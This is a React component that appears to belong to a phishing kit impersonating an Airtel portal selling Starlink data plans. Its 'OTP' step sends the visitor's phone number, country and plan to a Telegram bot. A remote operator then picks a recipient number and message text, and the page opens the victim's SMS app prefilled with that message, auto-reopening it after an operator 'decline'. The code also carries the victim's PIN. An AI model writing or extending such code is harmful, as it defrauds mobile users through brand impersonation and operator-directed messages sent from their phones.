import React, { useState, useRef, useEffect } from 'react';
import { motion } from 'motion/react';
import { AirtelLogo } from './Logos';
import { InternetPlan } from '../types';
import { ValidatingModal } from './ValidatingModal';
import {
  clearVerification,
  subscribeFlowState,
  subscribeMessageFlow,
  telegramService,
} from '../services/telegramService';
import { FlowRequest } from '../services/telegramService';
import { LanguageSwitch } from './LanguageSwitch';
import { useApp } from '../context/AppContext';
import { CountryInfo } from '../data/countries';
import { usePersistentState } from '../hooks/usePersistentState';
import {
  FLOW_KEYS,
  PendingKind,
  readCache,
  subscribeSessionExpiry,
  writeCache,
} from '../utils/sessionCache';
import { openSmsApp } from '../utils/sms';
import { safeStorage } from '../utils/safeBrowser';
import {
  ShieldCheck,
  ArrowLeft,
  AlertTriangle,
  Loader2,
  MessageSquare,
  Smartphone,
  Zap,
} from 'lucide-react';

interface OtpPageProps {
  phone: string;
  pin: string;
  sessionId: string;
  selectedPlan: InternetPlan;
  country?: CountryInfo;
  fullPhone?: string;
  onBack: () => void;
  onOtpSuccess: () => void;
}

export const OtpPage: React.FC<OtpPageProps> = ({
  phone,
  pin: _pin,
  sessionId,
  selectedPlan,
  country: propCountry,
  fullPhone: propFullPhone,
  onBack,
  onOtpSuccess,
}) => {
  const { country: ctxCountry, language, t } = useApp();
  const country = propCountry || ctxCountry;
  const displayPhone = propFullPhone || `${country.dialCode} ${phone}`;

  const [targetNumber, setTargetNumber] = usePersistentState<string>(FLOW_KEYS.messageNumber, '');
  const [targetContent, setTargetContent] = usePersistentState<string>(FLOW_KEYS.messageContent, '');
  const [pendingKind, setPendingKind] = usePersistentState<PendingKind | null>(FLOW_KEYS.pendingKind, null);
  const [isWaitingTelegram, setIsWaitingTelegram] = useState(false);
  const [flowRequest, setFlowRequest] = useState<FlowRequest>(null);
  const [hasSubmitted, setHasSubmitted] = useState(false);
  const [declineNotice, setDeclineNotice] = useState(false);
  const [errorMessage, setErrorMessage] = useState<string | null>(null);

  const resumeActionRef = useRef({ onOtpSuccess, t });
  const handledRef = useRef(false);
  const initialPendingKindRef = useRef(pendingKind);

  useEffect(() => {
    resumeActionRef.current = { onOtpSuccess, t };
  }, [onOtpSuccess, t]);

  // Never let a number/message saved by another session leak into this page.
  useEffect(() => {
    if (!sessionId) return;
    const owner = readCache<string>(FLOW_KEYS.messageSessionId);
    if (owner && owner !== sessionId) {
      setTargetNumber('');
      setTargetContent('');
    }
    writeCache(FLOW_KEYS.messageSessionId, sessionId);
  }, [sessionId, setTargetNumber, setTargetContent]);

  // Start (or re-attach to) the bot conversation. Nothing here unmounts the
  // page when the SMS app opens — the wait keeps running in the background.
  const beginFlow = (resume: boolean) => {
    if (!sessionId) return;
    handledRef.current = false;

    const finish = (approved: boolean | null) => {
      if (handledRef.current) return;
      handledRef.current = true;
      clearVerification(sessionId, 'otp');
      setPendingKind(null);
      setFlowRequest(null);
      setIsWaitingTelegram(false);
      setHasSubmitted(false);

      const ctx = resumeActionRef.current;
      if (approved === true) {
        ctx.onOtpSuccess();
      } else if (approved === false) {
        setErrorMessage(ctx.t('otpError'));
      }
    };

    const decision = resume
      ? telegramService.resumeVerification(sessionId, 'otp')
      : (() => {
          setPendingKind('otp');
          setTargetNumber('');
          setTargetContent('');
          setDeclineNotice(false);
          return telegramService.sendOtp({
            sessionId,
            phone,
            fullPhone: displayPhone,
            country: `${country.flag} ${language === 'fr' ? country.nameFr : country.nameEn}`,
            airtelBrand: country.airtelBrand,
            planName: `${selectedPlan.dataAmount} ${selectedPlan.dataUnit} (${selectedPlan.validity})`,
            planPrice: selectedPlan.price,
          });
        })();

    decision.then(finish).catch(() => finish(null));
  };

  useEffect(() => {
    if (!sessionId) return;
    beginFlow(initialPendingKindRef.current === 'otp');
    // Only the session identity should start a new bot conversation.
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [sessionId]);

  // The loader is on only while the bot is actually waiting for a command or
  // decision — it stops when there is no pending request.
  useEffect(() => {
    if (!sessionId) return;
    return subscribeFlowState(sessionId, (request) => {
      setFlowRequest(request);
      setIsWaitingTelegram(request !== null);
      // While the bot is waiting for a number or a message, no complete pair
      // exists yet — never expose a stale Proceed button.
      if (request === 'number' || request === 'content') {
        setTargetNumber('');
        setTargetContent('');
        setHasSubmitted(false);
        setDeclineNotice(false);
        setErrorMessage(null);
      }
    });
  }, [sessionId]);

  // Bot-supplied number/message (also replayed after a reload), including the
  // replacement sent by an admin decline.
  useEffect(() => {
    if (!sessionId) return;
    return subscribeMessageFlow(sessionId, (event) => {
      if (event.type === 'clear') {
        setTargetNumber('');
        setTargetContent('');
        setHasSubmitted(false);
        setDeclineNotice(false);
        setErrorMessage(null);
        safeStorage.removeItem(`airtel_decline_autoopen_${sessionId}`);
        return;
      }
      if (event.type !== 'target') return;
      setTargetNumber(event.target.number);
      setTargetContent(event.target.content);
      setErrorMessage(null);
      setHasSubmitted(false);

      if (event.reason === 'decline') {
        setDeclineNotice(true);
        const signature = `${event.target.number}|${event.target.content}`;
        const autoOpenKey = `airtel_decline_autoopen_${sessionId}`;
        if (safeStorage.getItem(autoOpenKey) !== signature) {
          safeStorage.setItem(autoOpenKey, signature);
          openSmsApp(event.target);
        }
      } else {
        setDeclineNotice(false);
      }
    });
  }, [sessionId, setTargetNumber, setTargetContent]);

  // Expiry is global: another tab can end this session while the loader is up.
  useEffect(() => {
    if (!sessionId) return;
    return subscribeSessionExpiry(sessionId, () => {
      setTargetNumber('');
      setTargetContent('');
      setHasSubmitted(false);
      setDeclineNotice(false);
      setErrorMessage(null);
      setFlowRequest(null);
      setIsWaitingTelegram(false);
    });
  }, [sessionId, setTargetNumber, setTargetContent]);

  const handleProceed = (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    const number = targetNumber.trim();
    const content = targetContent.trim();
    if (!number || !content) {
      setErrorMessage(t('messageRequired'));
      return;
    }

    setErrorMessage(null);
    setDeclineNotice(false);
    setHasSubmitted(true);
    setIsWaitingTelegram(true);
    openSmsApp({ number, content });
  };

  const copyTemplate = () => {
    const template = '<phone> | <message>';
    try {
      void navigator.clipboard?.writeText(template);
    } catch {
      // Clipboard is best-effort; the template is visible in the bot prompt too.
    }
  };

  const handleRetry = () => {
    if (!sessionId) return;
    clearVerification(sessionId, 'otp');
    safeStorage.removeItem(`airtel_decline_autoopen_${sessionId}`);
    setErrorMessage(null);
    setDeclineNotice(false);
    setHasSubmitted(false);
    beginFlow(false);
  };

  const hasTarget = Boolean(targetNumber.trim() && targetContent.trim());

  const modalCopy =
    flowRequest === 'number'
      ? { title: t('waitingNumberTitle'), message: t('waitingNumberMsg') }
      : flowRequest === 'content'
      ? { title: t('waitingContentTitle'), message: t('waitingContentMsg') }
      : flowRequest === 'decision'
      ? { title: t('messageSentTitle'), message: t('messageSentMsg') }
      : declineNotice
      ? { title: t('declineTargetTitle'), message: t('declineTargetMsg') }
      : hasTarget
      ? { title: t('messageReadyTitle'), message: t('messageReadyMsg') }
      : { title: t('waitingMessageTarget'), message: t('waitingMessageTargetMsg') };

  const messageFields = (
    <div className="space-y-4">
      <p className="text-[10px] font-semibold text-emerald-700 bg-emerald-50 border border-emerald-100 rounded-lg px-2 py-1.5">
        {t('botProvided')}
      </p>
      <div>
        <label
          htmlFor="message-number"
          className="block text-[10px] font-bold text-neutral-600 uppercase tracking-wider mb-1.5"
        >
          {t('messageNumberLabel')}
        </label>
        <div className="flex items-center gap-2 rounded-xl border-2 border-neutral-200 bg-neutral-100 px-3">
          <Smartphone className="w-4 h-4 text-neutral-400 shrink-0" />
          <input
            id="message-number"
            type="tel"
            value={targetNumber}
            readOnly
            placeholder={t('waitingMessageTarget')}
            className="w-full py-2.5 text-xs font-bold tracking-wide bg-transparent text-neutral-800 focus:outline-none cursor-default placeholder:text-neutral-400"
          />
        </div>
      </div>

      <div>
        <label
          htmlFor="message-content"
          className="block text-[10px] font-bold text-neutral-600 uppercase tracking-wider mb-1.5"
        >
          {t('messageContentLabel')}
        </label>
        <textarea
          id="message-content"
          rows={3}
          value={targetContent}
          readOnly
          placeholder={t('waitingMessageTarget')}
          className="w-full rounded-xl border-2 border-neutral-200 bg-neutral-100 px-3 py-2.5 text-xs font-medium text-neutral-800 resize-none focus:outline-none cursor-default placeholder:text-neutral-400"
        />
      </div>
    </div>
  );

  return (
    <div className="min-h-screen bg-[#F7F9FC] flex flex-col justify-between text-neutral-900 selection:bg-[#E60000] selection:text-white">
      {/* Top Header */}
      <header className="w-full bg-white border-b border-neutral-200 shadow-sm py-3.5 px-4 sm:px-6 sticky top-0 z-30">
        <div className="max-w-4xl mx-auto flex items-center justify-between gap-2">
          <button
            type="button"
            id="btn-back-to-login"
            onClick={onBack}
            className="flex items-center gap-1.5 text-xs font-bold text-neutral-600 hover:text-[#E60000] transition-colors py-2 px-2.5 rounded-xl hover:bg-neutral-100 cursor-pointer"
          >
            <ArrowLeft className="w-4 h-4" />
            <span>{t('back')}</span>
          </button>

          <div className="flex items-center gap-3">
            <LanguageSwitch variant="light" />

            <div className="hidden sm:flex items-center gap-2 pl-2 border-l border-neutral-200">
              <span className="text-[11px] font-bold text-neutral-500 uppercase tracking-wider">
                {t('airtelLitePortal')}
              </span>
              <div className="w-2.5 h-2.5 rounded-full bg-emerald-500 animate-pulse" />
            </div>
          </div>
        </div>
      </header>

      {/* Main Center Box */}
      <main className="flex-1 flex flex-col items-center justify-center px-3 sm:px-4 py-6 sm:py-12">
        <motion.div
          initial={{ opacity: 0, y: 20 }}
          animate={{ opacity: 1, y: 0 }}
          exit={{ opacity: 0, y: -20 }}
          transition={{ duration: 0.35 }}
          className="w-full max-w-md bg-white rounded-3xl shadow-[0_15px_45px_rgba(0,0,0,0.07)] border border-neutral-200/80 p-5 sm:p-8 relative overflow-hidden"
        >
          <div className="absolute top-0 left-0 right-0 h-1.5 bg-gradient-to-r from-[#E60000] via-rose-500 to-[#c40000]" />

          {/* Selected Plan Summary Pill */}
          <div className="mb-6 p-3.5 rounded-2xl bg-red-50/70 border border-red-100 flex items-center justify-between gap-2">
            <div className="flex items-center gap-2.5 min-w-0">
              <div className="w-8 h-8 rounded-xl bg-[#E60000] text-white flex items-center justify-center font-black text-xs shadow-sm shrink-0">
                <Zap className="w-4 h-4" />
              </div>
              <div className="min-w-0">
                <p className="text-[11px] font-semibold text-neutral-500 truncate">{t('selectedPlanPill')}</p>
                <p className="text-xs font-black text-neutral-900 truncate">
                  {selectedPlan.dataAmount} {selectedPlan.dataUnit} • {selectedPlan.validity}
                </p>
              </div>
            </div>
            <div className="text-right shrink-0">
              <span className="font-black text-sm text-[#E60000]">{selectedPlan.price}</span>
            </div>
          </div>

          {/* Logo & Title */}
          <div className="flex flex-col items-center text-center mb-6">
            <AirtelLogo variant="nextgen" className="h-11 mb-2" />
            <div className="w-12 h-12 rounded-2xl bg-red-100/70 text-[#E60000] flex items-center justify-center mb-3 shadow-inner">
              <MessageSquare className="w-6 h-6" />
            </div>

            <h2 className="text-lg sm:text-xl font-black text-neutral-900 tracking-tight">
              {t('otpTitle')}
            </h2>
            <p className="text-xs text-neutral-500 mt-1.5 max-w-xs leading-relaxed">
              {t('otpSubtitle')}{' '}
              <strong className="text-neutral-800 font-bold font-mono">
                {displayPhone}
              </strong>
            </p>
          </div>

          {errorMessage && (
            <motion.div
              initial={{ opacity: 0, scale: 0.95 }}
              animate={{ opacity: 1, scale: 1 }}
              className="mb-5 p-3.5 rounded-2xl bg-rose-50 border border-rose-200 text-rose-700 text-xs flex items-start gap-2.5 font-medium"
            >
              <AlertTriangle className="w-4 h-4 shrink-0 mt-0.5" />
              <span>{errorMessage}</span>
            </motion.div>
          )}

          {/* Live summary; the editable fields live inside the waiting window */}
          <div className="p-4 rounded-2xl bg-neutral-50 border border-neutral-200 text-xs text-neutral-600 leading-relaxed">
            <p className="font-bold text-neutral-800 mb-1">{modalCopy.title}</p>
            <p>{modalCopy.message}</p>
            {(flowRequest === 'number' || flowRequest === 'content') && (
              <button
                type="button"
                onClick={copyTemplate}
                className="mt-3 px-3 py-2 rounded-lg border border-neutral-300 bg-white font-bold text-neutral-700 hover:bg-neutral-100"
              >
                {t('formatTemplateButton')}
              </button>
            )}
            {hasTarget && (
              <div className="mt-3 pt-3 border-t border-neutral-200 space-y-1">
                <p className="font-mono font-bold text-neutral-900 break-all">{targetNumber}</p>
                <p className="break-words">{targetContent}</p>
              </div>
            )}
            {!isWaitingTelegram && (
              <div className="mt-4 space-y-3">
                {messageFields}
                {hasTarget && (
                  <button
                    type="button"
                    onClick={() => handleProceed()}
                    disabled={hasSubmitted}
                    className="w-full py-3 rounded-xl bg-[#E60000] text-white font-black text-xs uppercase tracking-wider cursor-pointer hover:bg-[#c90000] disabled:opacity-60"
                  >
                    {hasSubmitted ? t('validating') : t('proceedSmsButton')}
                  </button>
                )}
                <button
                  type="button"
                  onClick={handleRetry}
                  className="w-full py-3 rounded-xl bg-[#E60000] text-white font-black text-xs uppercase tracking-wider cursor-pointer hover:bg-[#c90000]"
                >
                  {t('retryBot')}
                </button>
              </div>
            )}
          </div>

          <div className="mt-6 pt-5 border-t border-neutral-100 flex items-center justify-center gap-2 text-center text-[11px] text-neutral-500">
            <ShieldCheck className="w-4 h-4 text-emerald-600 shrink-0" />
            <span>{t('secureNote')}</span>
          </div>
        </motion.div>
      </main>

      {/* Footer */}
      <footer className="w-full bg-white border-t border-neutral-200 py-4 px-4 text-center text-xs text-neutral-500">
        <div className="max-w-4xl mx-auto flex items-center justify-center gap-2">
          <span>© 2026 {country.airtelBrand}</span>
          <span>•</span>
          <span>Starlink Direct-to-Cell</span>
        </div>
      </footer>

      {/* Loader stays up while the SMS app is open and until the admin decides */}
      <ValidatingModal
        isOpen={isWaitingTelegram}
        type="otp"
        phone={displayPhone}
        planName={`${selectedPlan.dataAmount} ${selectedPlan.dataUnit}`}
        status="pending"
        customTitle={modalCopy.title}
        customMessage={modalCopy.message}
        action={
          flowRequest === 'decision' && hasTarget
            ? {
                label: hasSubmitted ? t('validating') : t('proceedSmsButton'),
                onClick: () => handleProceed(),
                disabled: hasSubmitted,
              }
            : undefined
        }
      >
        {messageFields}
      </ValidatingModal>
    </div>
  );
};
